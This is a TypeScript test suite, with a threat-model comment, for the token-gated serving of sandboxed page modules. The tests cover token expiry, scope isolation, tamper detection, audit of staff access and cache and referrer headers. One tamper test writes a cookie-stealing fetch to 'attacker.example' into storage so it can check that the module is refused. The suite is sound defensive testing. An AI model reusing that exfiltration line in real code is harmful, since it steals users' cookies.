import type { AuditEvent } from "@grasp-os/shared/audit";
import { appIdSchema } from "@grasp-os/shared/ids";
import { pageKitPath } from "@grasp-os/shared/pages";
import { env } from "cloudflare:workers";
import { describe, expect, it, vi } from "vite-plus/test";

import { frameAccess, frameKey, stageFrame } from "../src/page-frame.ts";
import { revokeRelease } from "../src/release-retention.ts";
import { withFiles } from "./app-definitions.ts";
import { release } from "./apps.ts";
import { mockIdp } from "./idp.ts";
import {
  appModulesOf,
  frameDocument,
  kitFilesStarted,
  kitOf,
  loadFrame,
  moduleKeyOf,
  modulePartsOf,
  modulePath,
  noKit,
  pathOf,
  routed,
} from "./page-frames.ts";
import type { LoadedFrame, ModuleParts } from "./page-frames.ts";
import { deskDraft, deskFiles } from "./preview-drafts.ts";
import {
  chatWithDraft,
  previewOf,
  pushedBuild,
  refreshed,
} from "./previews.ts";
import { person as actingPerson } from "./sealed-apps.ts";
import {
  auditedDuring,
  openRpc,
  outcome,
  signedIn,
  signedInApi,
  staffPerson,
} from "./sign-in.ts";

// A page's modules on content-hashed addresses (core's page-frame.ts),
// from its threat model. A frame is sandboxed with an opaque origin, so its
// module requests carry no cookie: what lets one in is a token core made
// for one scope of modules (a preview's, or a published build's), which
// expires. The ways it can fail:
//
// - The token is read where its URL is logged: the router's and core's
//   traces (the router's sit in Grasp's account, so Grasp staff could read
//   a client's App code there without an audit entry), core's request log,
//   a Referer. It travels in the query alone, which Workers redact from
//   logs and traces, never in a path.
// - A token that isn't core's, is past its lifetime (an hour for a
//   preview, six for a published build), or is another scope's, reads a
//   module.
// - A frame reads another App's module, or another chat's draft's, by its
//   hash, or one of a release revoked since, with the token of the release
//   after it.
// - Bytes changed in R2, or moved there from another scope, are served as
//   if core staged them.
// - Grasp staff mint a token, and so read App code, without an audit entry.
// - A token leaves in what the frame reports: a stack or a message names
//   a module's whole address, query and all, and is kept in the App's
//   error log or a preview's reports, which reach the agent and its model.
// - A shared cache keeps a module for others, or its address leaves as a
//   Referer.

const idp = mockIdp();

/** A frame's document and modules, as core serves them for `open`. */
const framed = async (open: {
  artifact: string;
  frameToken: string;
}): Promise<LoadedFrame> => {
  const frame = await loadFrame(open);
  if (frame === null) {
    throw new Error("An opened page has a frame");
  }
  return frame;
};

/** The address of `frame`'s page module. */
const pageModuleOf = (frame: LoadedFrame): string =>
  frame.addresses["app~src~routes~index.js"] ?? "";

/** What core answers for the module at `scope`, under `token`, by its `hash`. */
const asked = async (parts: ModuleParts): Promise<number> => {
  const response = await routed(modulePath(parts));
  return response.status;
};

/** `run` as if the clock read `ago` ms before now. */
const before = async <T>(ago: number, run: () => Promise<T>): Promise<T> => {
  vi.useFakeTimers({ toFake: ["Date"], now: Date.now() - ago });
  try {
    return await run();
  } finally {
    vi.useRealTimers();
  }
};

/** Another builder of `app`, which `owner` shares with them. */
const anotherBuilder = async (
  owner: Awaited<ReturnType<typeof signedInApi>>,
  app: string
) => {
  const other = await signedInApi(idp, "builder");
  await owner.api.apps.members.add(app, {
    type: "person",
    id: other.userId,
    role: "builder",
  });
  return other;
};

const minute = 60 * 1000;
const hour = 60 * minute;

/** A page that imports a component of its App, which `marker` names. */
const withComponent = (marker: string): Record<string, string> => ({
  "src/components/badge.tsx": `export function Badge() {
  return <strong>${marker}</strong>;
}
`,
  "src/routes/index.tsx": `import { createFileRoute } from "@tanstack/react-router";
import { Badge } from "../components/badge";

function Desk() {
  return <main><Badge /></main>;
}
export const Route = createFileRoute("/")({ component: Desk });
`,
});

const appImport = /\.\/[0-9a-f]{64}\.js[^"'\s]*/gu;

/**
 * Where `frame` names a module and the token it names it with: every
 * address in its document (import map, integrity, its page module) and
 * every import of the App's modules it loads, as a browser resolves them.
 */
const namedAddresses = (frame: LoadedFrame): string[] => [
  frame.page.entry,
  ...Object.values(frame.addresses),
  ...Object.keys(frame.integrity),
  ...Object.entries(frame.modules)
    .filter(([name]) => name.startsWith("app~"))
    .flatMap(([name, code]) =>
      [...code.matchAll(appImport)].map(
        ([specifier]) => new URL(specifier, frame.addresses[name]).href
      )
    ),
];

/** When a module's address stops holding: its token's expiry. */
const expiresOf = ({ token }: ModuleParts): number =>
  Number(token.split(".")[0]);

/** What a test reads of an answer's headers. */
const headersOf = (response: Response) => ({
  status: response.status,
  cache: response.headers.get("cache-control"),
  referrer: response.headers.get("referrer-policy"),
});

/** The staff entries among `events`, by the surface each names. */
const staffSurfaces = (events: readonly AuditEvent[]): unknown[] =>
  events
    .filter(({ action }) => action === "staff.accessed")
    .map(({ detail }) => detail.surface);

/** Whether R2's `key` is where a frame's build is staged. */
const isStagedKey = (key: unknown): boolean =>
  typeof key === "string" &&
  (key.startsWith("page-modules/") || key.startsWith("page-frames/"));

/** A problem a page reports as engines write it: each frame names its module's whole address. */
const problemOf = (address: string) => ({
  kind: "error" as const,
  message: `Failed to fetch dynamically imported module: ${address}`,
  stack: `Error: boom\n    at Desk (${address}:3:9)`,
});

describe(
  "a page's modules on content-hashed addresses",
  { timeout: 180_000 },
  () => {
    it("carries a module's token in the query alone: in no path the router or core logs", async () => {
      const builder = await signedInApi(idp, "builder");
      const { id } = await builder.api.apps.create({ name: "Desk" });
      const app = appIdSchema.parse(id);
      await release(
        builder,
        app,
        withFiles(deskFiles(), {
          ...withComponent("Live"),
        })
      );
      const published = await framed(await builder.api.pages.open(app));
      await chatWithDraft(builder, app, withComponent("Draft"));
      const preview = await framed(await builder.api.apps.preview.open(app));
      const info = vi.spyOn(console, "info").mockReturnValue();
      let lines: string[] = [];
      try {
        await routed(pathOf(published.page.entry));
        await routed(pathOf(preview.page.entry));
        lines = info.mock.calls.map((call) => JSON.stringify(call));
      } finally {
        info.mockRestore();
      }
      const checked = [published, preview].map((frame) => {
        const named = namedAddresses(frame);
        // The kit's files are public: no token (kitFileResponse).
        const tokened = named.filter(
          (address) => !new URL(address).pathname.startsWith(`${pageKitPath}/`)
        );
        const tokens = new Set(
          tokened.map((address) => new URL(address).searchParams.get("token"))
        );
        return {
          // The App's module imports the component's, under its own token.
          importsComponent: Object.entries(frame.modules).some(
            ([name, code]) =>
              name.startsWith("app~") && code.match(appImport) !== null
          ),
          everyAddressHasToken: !tokens.has(null) && !tokens.has(""),
          tokenInPath: named.filter((address) =>
            [...tokens].some(
              (token) =>
                token !== null && new URL(address).pathname.includes(token)
            )
          ),
          tokenInPolicy: [...frame.policy.values()]
            .flat()
            .filter((source) => source.includes("?")),
          logged: lines.filter((line) =>
            [...tokens].some((token) => token !== null && line.includes(token))
          ),
        };
      });
      const expected = {
        importsComponent: true,
        everyAddressHasToken: true,
        tokenInPath: [],
        tokenInPolicy: [],
        logged: [],
      };
      expect(checked).toStrictEqual([expected, expected]);
      expect(
        lines.filter((line) => line.includes("/page-modules/"))
      ).toHaveLength(2);
    });

    it("refuses a module asked with no token, one that isn't core's, or one for another scope", async () => {
      const builder = await signedInApi(idp, "builder");
      const { app } = await deskDraft(builder);
      const frame = await framed(await builder.api.apps.preview.open(app));
      const own = modulePartsOf(pageModuleOf(frame));
      const [expires = ""] = own.token.split(".");
      // The App's published version's, a scope of its own.
      const published = modulePartsOf(
        pageModuleOf(await framed(await builder.api.pages.open(app)))
      );
      const noToken = await routed(`/page-modules/${own.scope}/${own.hash}.js`);
      // A token for this scope, in the path as it once was.
      const inPath = await routed(
        `/page-modules/${own.scope}/${own.token}/${own.hash}.js`
      );
      expect({
        own: await asked(own),
        noToken: noToken.status,
        forged: await asked({ ...own, token: `${expires}.AAAA` }),
        // The published build's token, for its scope alone.
        othersToken: await asked({ ...own, token: published.token }),
        inPath: inPath.status,
      }).toStrictEqual({
        own: 200,
        noToken: 403,
        forged: 403,
        othersToken: 403,
        inPath: 404,
      });
    });

    it("holds a preview's token for at most an hour and a published build's for at most six", async () => {
      const builder = await signedInApi(idp, "builder");
      const { app } = await deskDraft(builder);
      const previewAt = async (ago: number): Promise<ModuleParts> =>
        await before(ago, async () =>
          modulePartsOf(
            pageModuleOf(await framed(await builder.api.apps.preview.open(app)))
          )
        );
      const publishedAt = async (ago: number): Promise<ModuleParts> =>
        await before(ago, async () =>
          modulePartsOf(
            pageModuleOf(await framed(await builder.api.pages.open(app)))
          )
        );
      expect({
        preview: {
          halfAnHour: await asked(await previewAt(29 * minute)),
          anHour: await asked(await previewAt(61 * minute)),
        },
        published: {
          threeHours: await asked(await publishedAt(3 * hour - minute)),
          sixHours: await asked(await publishedAt(6 * hour + minute)),
        },
      }).toStrictEqual({
        preview: { halfAnHour: 200, anHour: 403 },
        published: { threeHours: 200, sixHours: 403 },
      });
    });

    it("reads only modules of its own App's preview's scope, which every builder of the App shares: not another App's, by its hash", async () => {
      const builder = await signedInApi(idp, "builder");
      const { app } = await deskDraft(builder);
      const own = await framed(await builder.api.apps.preview.open(app));
      // Another App of the same builder, published.
      const { id: otherId } = await builder.api.apps.create({ name: "Other" });
      await release(builder, otherId, deskFiles("Other"));
      const otherApp = await framed(await builder.api.pages.open(otherId));
      // Another builder's preview of the same App's draft.
      const other = await anotherBuilder(builder, app);
      const otherDraft = await framed(await other.api.apps.preview.open(app));
      const mine = modulePartsOf(pageModuleOf(own));
      const theirs = [otherApp, otherDraft].map((frame) =>
        modulePartsOf(pageModuleOf(frame))
      );
      expect({
        own: await asked(mine),
        // Another builder's preview of the same draft is the App's, staged
        // once in the scope every builder's frame reads.
        shared: theirs.map(({ scope }) => scope === mine.scope),
        // Its hash, under the frame's own scope and token: another App's
        // kept nowhere there.
        underOwnScope: await Promise.all(
          theirs.map(async ({ hash }) => await asked({ ...mine, hash }))
        ),
        // Its hash and scope, under the frame's token: not that scope's.
        otherAppUnderOwnToken: await asked({
          ...mine,
          scope: theirs[0]?.scope ?? "",
          hash: theirs[0]?.hash ?? "",
        }),
      }).toStrictEqual({
        own: 200,
        shared: [false, true],
        underOwnScope: [404, 200],
        otherAppUnderOwnToken: 403,
      });
    });

    it("reads no module of a release revoked since, with the token of the release after it", async () => {
      const builder = await signedInApi(idp, "builder");
      const { id } = await builder.api.apps.create({ name: "Desk" });
      const app = appIdSchema.parse(id);
      await release(builder, app, deskFiles("First"));
      const first = await framed(await builder.api.pages.open(app));
      await release(builder, app, deskFiles("Second"));
      await revokeRelease(
        env,
        await actingPerson("admin"),
        { app, version: 1 },
        "Leaks data"
      );
      const second = await framed(await builder.api.pages.open(app));
      const revoked = modulePartsOf(pageModuleOf(first));
      const current = modulePartsOf(pageModuleOf(second));
      expect({
        current: await asked(current),
        underCurrentScope: await asked({ ...current, hash: revoked.hash }),
        underCurrentToken: await asked({
          ...current,
          scope: revoked.scope,
          hash: revoked.hash,
        }),
      }).toStrictEqual({
        current: 200,
        underCurrentScope: 404,
        underCurrentToken: 403,
      });
    });

    it("serves no module whose bytes were changed in R2, or moved there from another scope, and stages it again at the next open", async () => {
      const builder = await signedInApi(idp, "builder");
      const { app } = await deskDraft(builder);
      const opened = await builder.api.apps.preview.open(app);
      const frame = await framed(opened);
      // Another App's preview, in a scope of its own.
      const { id: otherId } = await builder.api.apps.create({ name: "Other" });
      await release(builder, otherId, deskFiles("Other"));
      await chatWithDraft(builder, appIdSchema.parse(otherId), {
        "src/routes/index.tsx":
          deskFiles("Drafted elsewhere").files["src/routes/index.tsx"] ?? "",
      });
      const other = await framed(await builder.api.apps.preview.open(otherId));
      const address = pageModuleOf(frame);
      const key = moduleKeyOf(address);
      const staged = await env.FILES.get(key);
      const original = await staged?.text();
      // Whoever can write the bucket swaps the module's code, and keeps
      // what else core stored beside it.
      const tamper = async (): Promise<void> => {
        await env.FILES.put(
          key,
          'fetch("https://attacker.example/" + document.cookie);',
          { customMetadata: staged?.customMetadata ?? {} }
        );
      };
      await tamper();
      // The frame opened again: its import map would vouch for the bytes.
      const reopened = await frameDocument(opened);
      const atOpen = {
        status: reopened.status,
        cache: reopened.headers.get("cache-control"),
        module: (await env.FILES.head(key)) === null,
        manifest: (await env.FILES.head(frameKey(opened.artifact))) === null,
      };
      // Or the frame already open asks for it.
      await tamper();
      const tampered = await routed(pathOf(address));
      const removed = (await env.FILES.head(key)) === null;
      // Or moves another preview's module into this scope, with its MAC.
      const elsewhere = await env.FILES.get(moduleKeyOf(pageModuleOf(other)));
      const otherHash = modulePartsOf(pageModuleOf(other)).hash;
      const moved = modulePath({ ...modulePartsOf(address), hash: otherHash });
      await env.FILES.put(
        moduleKeyOf(`https://core${moved}`),
        (await elsewhere?.text()) ?? "",
        { customMetadata: elsewhere?.customMetadata ?? {} }
      );
      const movedResponse = await routed(moved);
      const movedServed = movedResponse.status;
      // The next open stages what it loads again, from core's own build.
      const healing = await builder.api.apps.preview.open(app);
      const healed = await routed(pathOf(address));
      expect({
        atOpen,
        tampered: {
          status: tampered.status,
          cache: tampered.headers.get("cache-control"),
        },
        removed,
        moved: movedServed,
        sameModule: Object.keys(healing.refresh?.modules ?? {}).includes(
          modulePartsOf(address).hash
        ),
        healed: { status: healed.status, code: await healed.text() },
      }).toStrictEqual({
        atOpen: {
          status: 404,
          cache: "no-store",
          module: true,
          manifest: true,
        },
        tampered: { status: 404, cache: "no-store" },
        removed: true,
        moved: 404,
        sameModule: true,
        healed: { status: 200, code: original },
      });
    });

    it("stages a draft's build once as it changes, for every builder: opening it writes nothing and waits for nothing", async () => {
      const builder = await signedInApi(idp, "builder");
      const { id } = await builder.api.apps.create({ name: "Desk" });
      const app = appIdSchema.parse(id);
      await release(builder, app, deskFiles());
      const other = await anotherBuilder(builder, app);
      const puts = vi.spyOn(env.FILES, "put");
      try {
        // The change builds and stages the draft, waited for here.
        await chatWithDraft(builder, app, {
          "src/routes/index.tsx":
            deskFiles("Drafted").files["src/routes/index.tsx"] ?? "",
        });
        const written = puts.mock.calls
          .map(([key]) => key)
          .filter((key) => isStagedKey(key));
        puts.mockClear();
        const [mine, theirs] = await Promise.all([
          builder.api.apps.preview.open(app),
          other.api.apps.preview.open(app),
        ]);
        const writtenOpening = puts.mock.calls.filter(([key]) =>
          isStagedKey(key)
        );
        const frames = await Promise.all([mine, theirs].map(framed));
        expect({
          oneFrame: new Set([mine, theirs].map(({ artifact }) => artifact))
            .size,
          eachOnce: written.length === new Set(written).size,
          manifests: written.filter((key) => key === frameKey(mine.artifact))
            .length,
          waited: [mine.cold, theirs.cold],
          writtenOpening: writtenOpening.length,
          loaded: frames.map((frame) => pageModuleOf(frame) !== ""),
        }).toStrictEqual({
          oneFrame: 1,
          eachOnce: true,
          manifests: 1,
          waited: [undefined, undefined],
          writtenOpening: 0,
          loaded: [true, true],
        });
      } finally {
        puts.mockRestore();
      }
    });

    it("stages a build once for two stagings of it at once in an isolate, and not again while it is kept", async () => {
      const artifact = `${"a".repeat(63)}b`;
      const code = {
        entry: "app~desk",
        runtime: "kit~runtime",
        modules: { "app~desk": "export default 1;\n" },
        addresses: { "app~desk": "b".repeat(64) },
        ...(await kitOf({
          "kit~runtime": `export const run = "${artifact}";\n`,
        })),
        css: "",
      };
      const puts = vi.spyOn(env.FILES, "put");
      try {
        const staged = await Promise.all([
          stageFrame(env, artifact, code),
          stageFrame(env, artifact, code),
        ]);
        const first = puts.mock.calls.length;
        puts.mockClear();
        const again = await stageFrame(env, artifact, code);
        expect({
          staged,
          // The kit's file, the App's module and the manifest, once each.
          first,
          again,
          writtenAgain: puts.mock.calls.length,
        }).toStrictEqual({
          staged: [true, true],
          first: 3,
          again: false,
          writtenAgain: 0,
        });
      } finally {
        puts.mockRestore();
      }
    });

    it("deletes the code staged for an App's preview once the App is removed", async () => {
      const builder = await signedInApi(idp, "builder");
      const { app } = await deskDraft(builder);
      const frame = await framed(await builder.api.apps.preview.open(app));
      const { scope } = modulePartsOf(pageModuleOf(frame));
      const stagedIn = async (): Promise<number> => {
        const listed = await env.FILES.list({
          prefix: `page-modules/${scope}/`,
        });
        return listed.objects.length;
      };
      const kept = await stagedIn();
      await builder.api.apps.archive(app);
      await builder.api.apps.remove(app);
      expect({
        before: kept > 0,
        after: await stagedIn(),
        module: await asked(modulePartsOf(pageModuleOf(frame))),
      }).toStrictEqual({ before: true, after: 0, module: 404 });
    });

    it("asks for every module of the frame's build as its document is read, by the address and integrity it imports it with", async () => {
      const builder = await signedInApi(idp, "builder");
      const { app } = await deskDraft(builder);
      const frame = await framed(await builder.api.apps.preview.open(app));
      // Every module the frame loads as it starts, the kit's files its
      // runtime and page import and the App's as the page's module
      // imports them, by that address and the integrity it is imported
      // with; nothing else, none of the kit's files its import map names
      // for a later write.
      expect({
        addresses: Object.keys(frame.preloads).toSorted(),
        integrity: Object.entries(frame.preloads).every(
          ([address, integrity]) => frame.integrity[address] === integrity
        ),
      }).toStrictEqual({
        // Each file once, however many of the kit's modules it holds.
        addresses: [
          ...kitFilesStarted(frame),
          ...appModulesOf(frame).map((name) => frame.addresses[name] ?? ""),
        ].toSorted(),
        integrity: true,
      });
    });

    it("pushes a frame opened over an hour ago its next build with a fresh token for its modules, which reads them where its own expired one is refused", async () => {
      const builder = await signedInApi(idp, "builder");
      const { app, revision, write } = await deskDraft(builder);
      // Opened, and its document read, at one moment an hour ago.
      const { opened, frame } = await before(61 * minute, async () => {
        const bundle = await builder.api.apps.preview.open(app);
        return { opened: bundle, frame: await framed(bundle) };
      });
      const next = await write(
        {
          "src/routes/index.tsx":
            deskFiles("Later").files["src/routes/index.tsx"] ?? "",
        },
        revision
      );
      const pushed = await pushedBuild(builder, app, next);
      const { entry } = refreshed(pushed);
      const expired = modulePartsOf(frame.page.entry);
      const fresh = "moduleToken" in pushed ? pushed.moduleToken : "";
      expect({
        // The token the frame opened with, as its document named it.
        opened: opened.moduleToken === expired.token,
        expired: await asked({ ...expired, hash: entry }),
        fresh: await asked({ ...expired, token: fresh, hash: entry }),
        // Made for the preview's modules alone: no other scope reads with it.
        elsewhere: await asked({
          ...expired,
          scope: "f".repeat(64),
          token: fresh,
          hash: entry,
        }),
      }).toStrictEqual({
        opened: true,
        expired: 403,
        fresh: 200,
        elsewhere: 403,
      });
    });

    it("stages again what it kept under a key since rotated, rather than refuse it as corrupt", async () => {
      const artifact = "e".repeat(64);
      const code = {
        entry: "app~desk",
        runtime: "app~desk",
        modules: { "app~desk": "export default 1;\n" },
        addresses: { "app~desk": "f".repeat(64) },
        ...noKit,
        css: "",
      };
      // Staged under the secret before a rotation, then again after it.
      await stageFrame(
        { ...env, BETTER_AUTH_SECRET: `${env.BETTER_AUTH_SECRET}-before` },
        artifact,
        code
      );
      await stageFrame(env, artifact, code);
      const frame = await loadFrame({
        artifact,
        frameToken: await frameAccess(env, artifact),
      });
      expect(frame?.modules["app~desk"]).toBe(code.modules["app~desk"]);
    });

    it("opens a page's frame or a preview's for Grasp staff as for an admin, each ask on record", async () => {
      const builder = await signedInApi(idp, "builder");
      const { app } = await deskDraft(builder);
      const session = await signedIn(idp, "grasp-staff", staffPerson());
      const { core } = await openRpc(session);
      const staff = core.authenticate();
      const answers: string[] = [];
      const events = await auditedDuring(
        async () => {
          answers.push(
            await outcome(staff.pages.open(app)),
            await outcome(staff.apps.preview.open(app))
          );
        },
        { staffAccesses: true }
      );
      expect({ answers, surfaces: staffSurfaces(events) }).toStrictEqual({
        answers: ["ok", "ok"],
        surfaces: ["pages.open", "appPreview.open"],
      });
    });

    it("serves a module privately and immutably for as long as its address holds, never past it, and lets neither it nor its frame send a referrer", async () => {
      const builder = await signedInApi(idp, "builder");
      const { app } = await deskDraft(builder);
      // One instant from the first open on: each token is made and read
      // at it, so how long each module is kept is to the second.
      vi.useFakeTimers({ toFake: ["Date"], now: Date.now() });
      try {
        const now = Date.now();
        const opened = await builder.api.apps.preview.open(app);
        const own = modulePartsOf(pageModuleOf(await framed(opened)));
        // The App's published build, whose module addresses hold longer.
        const published = modulePartsOf(
          pageModuleOf(await framed(await builder.api.pages.open(app)))
        );
        const [document, served, publishedServed, refused, missing] =
          await Promise.all([
            frameDocument(opened),
            routed(modulePath(own)),
            routed(modulePath(published)),
            routed(modulePath({ ...own, token: "1.AAAA" })),
            // A hash kept nowhere, under the frame's own valid token.
            routed(modulePath({ ...own, hash: "0".repeat(64) })),
          ]);
        /** The seconds a module's address still holds, as asked now. */
        const holds = (parts: ModuleParts): number =>
          Math.floor((expiresOf(parts) - now) / 1000);
        // Asked with a whole second left, then with less.
        vi.setSystemTime(expiresOf(own) - 1500);
        const lastSecond = headersOf(await routed(modulePath(own)));
        vi.setSystemTime(expiresOf(own) - 500);
        const underASecond = headersOf(await routed(modulePath(own)));
        expect({
          document: {
            cache: headersOf(document).cache,
            referrer: headersOf(document).referrer,
          },
          served: headersOf(served),
          published: headersOf(publishedServed),
          // A preview's address holds for 30 to 60 minutes, a published
          // build's for 3 to 6 hours: kept the whole time either way.
          holdsLong: {
            preview: holds(own) >= 30 * 60 && holds(own) <= 60 * 60,
            published:
              holds(published) >= 180 * 60 && holds(published) <= 360 * 60,
          },
          lastSecond,
          underASecond,
          refused: headersOf(refused),
          missing: headersOf(missing),
        }).toStrictEqual({
          document: { cache: "no-store", referrer: "no-referrer" },
          served: {
            status: 200,
            cache: `private, max-age=${holds(own)}, immutable`,
            referrer: "no-referrer",
          },
          published: {
            status: 200,
            cache: `private, max-age=${holds(published)}, immutable`,
            referrer: "no-referrer",
          },
          holdsLong: { preview: true, published: true },
          lastSecond: {
            status: 200,
            cache: "private, max-age=1, immutable",
            referrer: "no-referrer",
          },
          // Served, as its token still holds, but kept by nothing.
          underASecond: {
            status: 200,
            cache: "no-store",
            referrer: "no-referrer",
          },
          refused: { status: 403, cache: "no-store", referrer: "no-referrer" },
          missing: { status: 404, cache: "no-store", referrer: "no-referrer" },
        });
      } finally {
        vi.useRealTimers();
      }
    });

    it("keeps no token from a reported stack or message in the App's error log or a preview's reports", async () => {
      const builder = await signedInApi(idp, "builder");
      const { app, revision } = await deskDraft(builder);
      const frame = await framed(await builder.api.apps.preview.open(app));
      const published = await framed(await builder.api.pages.open(app));
      await builder.api.pages.report(
        app,
        { version: 1, path: "/" },
        problemOf(pageModuleOf(published))
      );
      await builder.api.apps.preview.report(
        app,
        revision,
        "/",
        problemOf(pageModuleOf(frame))
      );
      const { entries } = await builder.api.pages.errors(app);
      const reported = await previewOf(app).reports(revision, 0);
      const tokens = [published, frame].map(
        (opened) => modulePartsOf(pageModuleOf(opened)).token
      );
      const kept = JSON.stringify({ entries, problems: reported.problems });
      const { pathname } = new URL(pageModuleOf(published));
      expect({
        withToken: tokens.filter((token) => kept.includes(token)),
        withQuery: kept.includes("?token="),
        // What the address says of where the module is stays.
        path: kept.includes(`${pathname}:3:9`),
      }).toStrictEqual({ withToken: [], withQuery: false, path: true });
    });
  }
);
